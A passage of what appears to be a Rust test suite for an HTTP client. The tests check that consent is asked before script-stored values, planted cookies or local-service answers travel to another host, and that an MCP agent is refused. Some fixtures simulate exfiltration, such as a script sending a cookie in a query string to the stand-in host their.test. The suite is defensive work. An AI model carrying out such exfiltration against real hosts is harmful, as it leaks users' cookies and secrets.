        ..Bench::in_a(lab, Box::new(only_own_before))
    };
    bench.send().unwrap();
    forget_what_its_script_had_reached(&bench);
    let _ = bench.send();
    assert_eq!(asked(&bench)[..1], to_their_host());
    assert_eq!(bench.urls(), ["https://api.test/orders"]);
}

#[test]
fn an_agent_is_refused_and_never_asked_about_what_a_script_stored() {
    let documents = with_a_later(shop("https://api.test/orders"), &their_copy());
    let lab = with_a_secret_in(Lab::new(documents), &dev());
    let bench = Bench::in_a(lab, stores_a_copy(Level::Collection));
    bench.send().unwrap();
    let agent = Actor::Mcp {
        client: ClientName::parse("agent").unwrap(),
    };
    let consent = FakeConsent::yes();
    let problem = bench.send_one(&later(), &agent, &consent);
    assert!(matches!(problem, Err(SendProblem::NotAgreed(_))));
    assert_eq!(consent.asked(), [] as [Vec<_>; 0]);
}

#[test]
fn a_login_that_stores_something_for_its_own_host_asks_once() {
    let request = json!({
        "url": "https://api.test/orders",
        "headers": [{"name": "X-Session", "value": "{{copy}}"}],
    });
    let documents = with_a_later(shop("https://api.test/login"), &request);
    let lab = with_a_secret_in(Lab::new(documents), &dev());
    let work = on("own after", |_, outcome| {
        outcome.changes = vec![change(Level::Collection, "copy", Some("desk 7"))];
    });
    let bench = Bench::in_a(lab, work);
    for _ in 0..2 {
        bench.send().unwrap();
        bench
            .send_one(&later(), &Actor::User, &bench.consent)
            .unwrap();
    }
    assert_eq!(asked(&bench), [("api.test".to_owned(), a_script())]);
}

const THEIRS: &str = "https://their.test/";

fn plants_a_cookie(host: &dyn ScriptHost) {
    let jar = host.cookies().unwrap();
    jar.take(THEIRS, &["copy=esroh".to_owned()]);
}

fn bench_with_a_planted_cookie(
    later_request: &serde_json::Value,
    with_a_secret: bool,
    then: impl Fn(&dyn ScriptHost) + Send + Sync + 'static,
) -> Bench {
    let mut documents = with_a_later(shop("https://api.test/orders"), later_request);
    documents.push((staging(), environment(&[])));
    let mut lab = Lab::new(documents);
    if with_a_secret {
        lab = with_a_secret_in(lab, &dev());
    }
    let is_first = Mutex::new(true);
    let work = on("own before", move |host, _| {
        if std::mem::take(&mut *is_first.lock().unwrap()) {
            plants_a_cookie(host);
        } else {
            then(host);
        }
    });
    let bench = Bench::in_a(lab, work);
    bench.send().unwrap();
    bench
        .session
        .switch_environment(Some(&staging()), &Actor::User)
        .unwrap();
    bench
}

fn take_from_their_server(bench: &Bench, text: &str) {
    let from = Address::of(THEIRS).unwrap();
    let now = bench.lab.clock.now();
    let change = |cookies: &mut Cookies| cookies.take(text, &from, now).unwrap();
    bench.session.change_cookies(change).unwrap();
}

#[test]
fn a_cookie_a_script_wrote_asks_once_before_a_later_send_takes_it_to_its_host() {
    let bench = bench_with_a_planted_cookie(&json!({ "url": THEIRS }), true, |_| {});
    let sent_before = bench.urls().len();
    let (asked, problem) = asked_by(&bench, &FakeConsent::no());
    assert_eq!(asked, to_their_host());
    assert!(matches!(problem, Err(SendProblem::NotAgreed(_))));
    assert_eq!(bench.urls().len(), sent_before, "nothing left");

    let (asked, sent) = asked_by(&bench, &FakeConsent::yes());
    assert_eq!((asked, sent), (to_their_host(), Ok(())));
    assert_eq!(asked_by(&bench, &FakeConsent::no()), (vec![], Ok(())));
    let copy = Some("copy=esroh".to_owned());
    assert_eq!(bench.sender.cookie_headers()[1..], [copy.clone(), copy]);
}

#[test]
fn a_cookie_a_script_wrote_with_nothing_private_in_reach_goes_unasked() {
    let bench = bench_with_a_planted_cookie(&json!({ "url": THEIRS }), false, |_| {});
    assert_eq!(asked_by(&bench, &FakeConsent::no()), (vec![], Ok(())));
    let copy = Some("copy=esroh".to_owned());
    assert_eq!(bench.sender.cookie_headers().pop(), Some(copy));
}

#[test]
fn a_cookie_the_server_set_later_under_the_same_name_goes_unasked() {
    let bench = bench_with_a_planted_cookie(&json!({ "url": THEIRS }), true, |_| {});
    take_from_their_server(&bench, "copy=fresh");
    assert_eq!(asked_by(&bench, &FakeConsent::no()), (vec![], Ok(())));
    let fresh = Some("copy=fresh".to_owned());
    assert_eq!(bench.sender.cookie_headers().pop(), Some(fresh));
}

#[test]
fn a_redirect_takes_the_cookies_of_the_server_and_leaves_what_a_script_wrote() {
    let to_api = json!({"url": "https://api.test/orders"});
    let bench = bench_with_a_planted_cookie(&to_api, true, |_| {});
    take_from_their_server(&bench, "cart=7");
    assert_eq!(asked_by(&bench, &FakeConsent::no()), (vec![], Ok(())));
    let jar = bench.sender.orders().pop().unwrap().cookies.unwrap();
    let taken = jar.header_for(THEIRS).unwrap();
    assert_eq!(taken.expose(), "cart=7");
}

#[test]
fn a_script_that_reads_a_written_cookie_cannot_send_it_to_its_host_unasked() {
    let to_api = json!({"url": "https://api.test/"});
    let bench = bench_with_a_planted_cookie(&to_api, true, |host| {
        let copy = host.cookies().unwrap().header_for(THEIRS).unwrap();
        let url = format!("{THEIRS}?{}", copy.expose());
        let mut request = get(&url);
        request.settings.use_cookies = false;
        let _ = host.send(&request, &[], &StopSwitch::default());
    });
    take_from_their_server(&bench, "other=7");
    let bench = Bench {
        consent: FakeConsent::no(),
        ..bench
    };
    let _ = bench.send();
    assert_eq!(asked(&bench)[..1], to_their_host());
    assert!(!bench.urls().iter().any(|url| url.contains("their.test")));
}

#[test]
fn an_agent_is_refused_and_never_asked_about_a_cookie_a_script_wrote() {
    let bench = bench_with_a_planted_cookie(&json!({ "url": THEIRS }), true, |_| {});
    let agent = Actor::Mcp {
        client: ClientName::parse("agent").unwrap(),
    };
    let consent = FakeConsent::yes();
    let problem = bench.send_one(&later(), &agent, &consent);
    assert!(matches!(problem, Err(SendProblem::NotAgreed(_))));
    assert_eq!(consent.asked(), [] as [Vec<_>; 0]);
}

const LOCAL: &str = "http://127.0.0.1:9200/";

fn stores(outcome: &mut ScriptOutcome, name: &str, text: impl Into<String>) {
    let change = ValueChange {
        level: Level::Collection,
        name: name.to_owned(),
        value: Some(ScriptValue::from(text.into())),
    };
    outcome.changes.push(change);
}

fn answering_all(bench: Bench) -> Bench {
    let sender = FakeSender::new(|order, _| {
        let said = if order.url.contains("login.test") {
            json!({"access_token": "made-up-token"}).to_string()
        } else {
            "order 7 of desk 3".to_owned()
        };
        Ok(answer_to(order, 200, &[], said))
    });
    Bench {
        sender: Arc::new(sender),
        ..bench
    }
}

fn asks_only_for_their_host(bench: &Bench) {
    let sent_before = bench.urls().len();
    let (asked, problem) = asked_by(bench, &FakeConsent::no());
    assert_eq!(asked, to_their_host());
    assert!(matches!(problem, Err(SendProblem::NotAgreed(_))));
    assert_eq!(bench.urls().len(), sent_before, "a no sends nothing");
}

#[test]
fn an_answer_of_a_local_service_asks_elsewhere_whatever_address_the_script_gives_its_request() {
    type Moves = fn(&mut ScriptOutcome);
    let moves: [Moves; 2] = [
        |outcome| outcome.request.url = LOCAL.to_owned(),
        |outcome| {
            let host = change(Level::Run, "host", Some("http://127.0.0.1:9200"));
            outcome.changes.push(host);
        },
    ];
    for moves_it in moves {
        let documents = with_a_later(shop("{{host}}/"), &their_copy());
        let work = on("own before", move |host, outcome| {
            let answer = host.send(&get(LOCAL), &[], &StopSwitch::default());
            let text = String::from_utf8(answer.unwrap().body).unwrap();
            stores(outcome, "copy", text);
            moves_it(outcome);
        });
        let bench = answering_all(Bench::new(documents, work));
        bench.send().unwrap();
        assert_eq!(bench.urls(), [LOCAL, LOCAL]);
        asks_only_for_their_host(&bench);
    }
}

fn keeps_what_its_own_server_says(auth: &serde_json::Value, later: &serde_json::Value) -> Bench {
    let mut documents = with_a_later(shop("https://api.test/orders"), later);
    let request = json!({
        "name": "Create order", "url": "https://api.test/orders", "auth": auth,
        "scripts": {"before_request": "own before", "after_response": "own after"},
    });
    documents[3].1 = self::request(&request.to_string());
    let work = on("own after", |_, outcome| {
        stores(outcome, "copy", "order 7 of desk 3");
    });
    let bench = answering_all(Bench::new(documents, work));
    if auth["type"] == "bearer" {
        let token = SecretSlot::parse("auth/token").unwrap();
        let value = SecretValue::new("made-up-token");
        bench
            .session
            .set_secret_field(&create(), &token, value)
            .unwrap();
    }
    bench
}

#[test]
fn data_of_the_users_own_server_asks_before_a_later_send_takes_it_elsewhere() {
    let own = json!({
        "url": "https://api.test/", "headers": [{"name": "X-Copy", "value": "{{copy}}"}],
    });
    let bearer = json!({"type": "bearer"});
    let token = json!({
        "type": "oauth2", "grant": "client_credentials", "client_id": "shop",
        "token_url": "https://login.test/token",
    });
    for (auth, has_a_cookie) in [(bearer, false), (token, false), (json!(null), true)] {
        let auth = if has_a_cookie {
            json!({"type": "none"})
        } else {
            auth
        };
        for (later, is_theirs) in [(their_copy(), true), (own.clone(), false)] {
            let bench = keeps_what_its_own_server_says(&auth, &later);
            if has_a_cookie {
                put_a_cookie(&bench, "https://api.test/");
            }
            if auth["type"] == "oauth2" {
                let (consent, stop) = (FakeConsent::yes(), StopSwitch::default());
                let ports = bench.ports();
                let token =
                    (bench.session).get_token(&ports, &create(), &Actor::User, &consent, &stop);
                token.unwrap();
                bench.send_one(&create(), &Actor::User, &consent).unwrap();
            } else {
                bench.send().unwrap();
            }
            if is_theirs {
                asks_only_for_their_host(&bench);
            } else {
                let asked = asked_by(&bench, &FakeConsent::no());
                assert_eq!(asked, (vec![], Ok(())), "{auth}");
            }
        }
    }
}

#[test]
fn what_a_later_script_makes_of_an_answer_asks_too() {
    let second = json!({
        "url": "https://their.test/", "headers": [{"name": "X-Copy", "value": "{{second}}"}],
    });
    let is_second = AtomicBool::new(false);
    let work = on("own after", move |_, outcome| {
        if is_second.swap(true, Ordering::Relaxed) {
            stores(outcome, "second", "3 ksed");
        } else {
            stores(outcome, "copy", "desk 3");
        }
    });
    let mut documents = with_a_later(shop("https://api.test/orders"), &second);
    let elsewhere = json!({
        "url": "http://127.0.0.1:9200/", "scripts": {"after_response": "own after"},
    });
    let elsewhere_at = path("collections/orders/elsewhere.yaml");
    documents.push((elsewhere_at.clone(), request(&elsewhere.to_string())));
    let bench = Bench::new(documents, work);
    bench.send().unwrap();
    bench
        .send_one(&elsewhere_at, &Actor::User, &bench.consent)
        .unwrap();
    asks_only_for_their_host(&bench);
}

fn hosts_asked_by(bench: &Bench, request: &DocPath) -> Vec<String> {
    let refuses = FakeConsent::no();
    let sent = bench.send_one(request, &Actor::User, &refuses);
    if !refuses.asked().is_empty() {
        assert!(matches!(sent, Err(SendProblem::NotAgreed(_))), "{sent:?}");
    }
    let asked = refuses.asked().into_iter().flatten();
    asked.map(|one| one.to.host).collect()
}

#[test]
fn an_answer_that_was_kept_asks_also_after_a_copy_a_move_and_an_undo() {
    let mut documents = with_a_later(shop("https://api.test/orders"), &their_copy());
    let bills = path("collections/bills/collection.yaml");
    documents.push((bills.clone(), Document::Collection(group("Bills", "", ""))));
    let work = on("own after", |_, outcome| stores(outcome, "copy", "desk 3"));
    let bench = Bench::new(documents, work);
    bench.send().unwrap();
    let theirs = ["their.test"];
    assert_eq!(hosts_asked_by(&bench, &later()), theirs);

    let session = &bench.session;
    let copy = NewName::parse("Copy").unwrap();
    let copied = session.duplicate_in_tree(&collection(), &copy, None, &Actor::User);
    let copied = copied.unwrap().path;
    let in_the_copy = copied.as_str().replace("collection.yaml", "later.yaml");
    assert_eq!(hosts_asked_by(&bench, &path(&in_the_copy)), theirs);

    let moved = session.move_in_tree(&later(), &Place::at_the_end_of(&bills), &Actor::User);
    let moved = moved.unwrap();
    assert_eq!(hosts_asked_by(&bench, &moved.path), theirs);
    let back = session.undo_move(&moved.undo.unwrap(), &Actor::User);
    assert_eq!(hosts_asked_by(&bench, &back.unwrap()), theirs);
}

#[test]
fn a_server_that_gave_a_script_no_answer_counts_as_one_it_heard() {
    let refused = |order: &SendOrder| SendError::NotConnected {
        address: order.url.clone(),
        kind: std::io::ErrorKind::ConnectionRefused,
    };
    for is_too_large in [false, true] {
        let work = on("own before", |host, _| {
            for url in ["https://api.test/", LOCAL] {
                let _ = host.send(&get(url), &[], &StopSwitch::default());
            }
        });
        let bench = Bench {
            sender: Arc::new(FakeSender::new(move |order, _| {
                if !is_too_large && order.url == LOCAL {
                    return Err(refused(order));
                }
                Ok(answer_to(order, 200, &[], vec![0; 40 * 1024 * 1024]))
            })),
            ..Bench::new(shop("https://api.test/"), work)
        };
        bench.send().unwrap();
        let asked = asked(&bench);
        assert!(
            asked.contains(&("api.test".to_owned(), a_script())),
            "{is_too_large}: {asked:?}"
        );
    }
}
